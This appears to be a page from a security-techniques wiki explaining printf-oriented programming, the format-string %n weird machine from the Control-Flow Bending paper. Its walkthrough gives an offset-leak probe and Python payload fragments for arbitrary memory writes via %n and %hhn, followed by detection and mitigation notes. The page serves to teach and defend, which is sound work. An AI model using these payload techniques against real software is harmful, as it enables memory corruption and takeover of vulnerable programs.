# printf-Oriented Programming

> A single format-string-controlled `printf` call is Turing-complete: `%n` writes, positional (`%N$`) arguments, and width specifiers compose a weird machine that performs arbitrary computation and memory writes from one bug — even under a shadow stack.

## Mechanism

!!! note "Why it works"
    `printf` is not just an output function — given control of the **format
    string**, it is a small interpreter. The lever is `%n`, which "**writes the
    number of bytes printed so far**" to a pointer argument instead of printing.
    Carlini, Barresi, Payer, Wagner and Gross showed in *Control-Flow Bending*
    (USENIX Security 2015) that this makes a single `printf` invocation
    Turing-complete; they named the technique **printf-oriented programming**.

    Three format features supply the machine:

    - **`%n` / `%hhn`** are the *write* primitive. `%hhn` stores the byte count
      **mod 256** to a `char*`, giving a controllable single-byte write whose
      value is set by how much output the format produced before it.
    - **Positional arguments** (`%2$d`, `%3$hhn`) let the format **re-read the
      same argument slots out of order**, so one stack/argument layout can be
      addressed like registers.
    - **Width specifiers** (`%8d`, `%255d`, `%*$d`) inflate the printed byte
      count to a chosen constant, which is exactly the value `%n` then writes.

    The invariant: *the value `%n` writes is fully determined by the format
    string the attacker controls*, and positional args let that string compute
    over chosen memory cells. Because every transfer of control stays inside the
    legitimate `printf` call, the attack mounts arbitrary computation **without
    ever returning** — so a [shadow stack](intel-cet-shadow-stack.md) or
    coarse [CFI](clang-cfi.md) does not interrupt it. The paper reports the
    technique worked against all but one tested binary.

## Walkthrough

The classic primitive: an attacker-controlled format string fed straight to
`printf` (a [format-string-write](../primitive/format-string-write.md) bug).

**1. Find your controlled argument offset.** Leak the position of your buffer in
the varargs:

```text
$ ./vuln 'AAAA.%p.%p.%p.%p.%p.%p'
AAAA.0x7fffffffe2c0.0x1.0x7ffff7...0x41414141...
                                  ^ our 'AAAA' appears at arg position 6
```

**2. Arbitrary write with `%n`.** Place the target address in the buffer, then
use a positional `%n` to write the printed byte count to it:

```python
# write the value `count` to address `target` (4 bytes via %n)
payload  = p64(target)                 # arg slot 6 holds the pointer
payload += b'%' + str(count - 8).encode() + b'c'  # pad output to `count`
payload += b'%6$n'                     # *target = bytes_printed
```

`%6$n` dereferences argument slot 6 (our `target`) and stores the running byte
count — an arbitrary-write where the *value* is the field width and the *address*
is the pointer we planted.

**3. Byte-granular writes with `%hhn`.** To write a full controlled value
without printing billions of pad bytes, split it into four `%hhn` writes, each
padded to the next byte modulo 256:

```python
# write 0xdeadbeef one byte at a time to target..target+3
for i, b in enumerate(bytes_in_print_order(0xdeadbeef)):
    payload += f"%{pad_to(b)}c%{slot+i}$hhn".encode()
```

**4. Weird-machine encoding (printf-oriented programming).** Carlini encodes a
bit as output length — "the zero bit is represented by the sequence `00 00`" and
"the one-bit is represented by the sequence `xx 00` where `xx` is any non-zero
byte" — so `strlen` of a cell is `1` or `0`. Logic gates fall out of `%s`+`%hhn`:

```c
// OR:  *c = strlen(a) + strlen(b)
printf("%1$s%2$s%3$hhn", a, b, c);
// NOT: *b = (strlen(a) + 255) % 256   -> inverts the bit
printf("%1$255d%1$s%2$hhn", a, b);
```

Chaining these (with the call placed in a loop that re-feeds the format string)
yields arbitrary computation entirely inside `printf`.

!!! warning "FORTIFY narrows it"
    `_FORTIFY_SOURCE` and `-Wformat-security` reject `%n` in writable format
    strings and flag non-literal formats; glibc additionally refuses `%n` when
    the format lives in writable memory. Real targets typically still expose
    `%n` via constant-format logging or partial control.

## Detection

A format string containing `%n`/`%hhn` reaching `printf`/`fprintf`/`syslog` with
a non-constant format argument is the tell. Compile-time `-Wformat`
`-Wformat-security` and the FORTIFY runtime abort on writable-format `%n` are the
standard tripwires; fuzzing on `%n`-bearing inputs surfaces the bug.

## Mitigation

(*Residual risk / bypass.*) Because the computation never leaves the `printf`
frame, return-address defenses — stack canaries, shadow stacks, return-edge CFI —
do not stop it; that is the paper's central point against CFI. The durable fixes
are upstream: never pass attacker data as a format string, build with FORTIFY,
and forbid `%n` in writable formats. Where only a constrained format leaks,
attackers fall back to plain [format-string-write](../primitive/format-string-write.md)
/ [format-string-read](../primitive/format-string-read.md) primitives and
[ret2dlresolve](../primitive/ret2dlresolve.md)-style follow-ons.

## References

- N. Carlini, A. Barresi, M. Payer, D. Wagner, T. R. Gross. *Control-Flow
  Bending: On the Effectiveness of Control-Flow Integrity.* USENIX Security 2015. —
  <https://www.usenix.org/conference/usenixsecurity15/technical-sessions/presentation/carlini>
- N. Carlini. *printf-tac-toe — tic-tac-toe in a single call to printf* (README:
  printf Turing-completeness writeup). —
  <https://github.com/carlini/printf-tac-toe/blob/master/README.md>
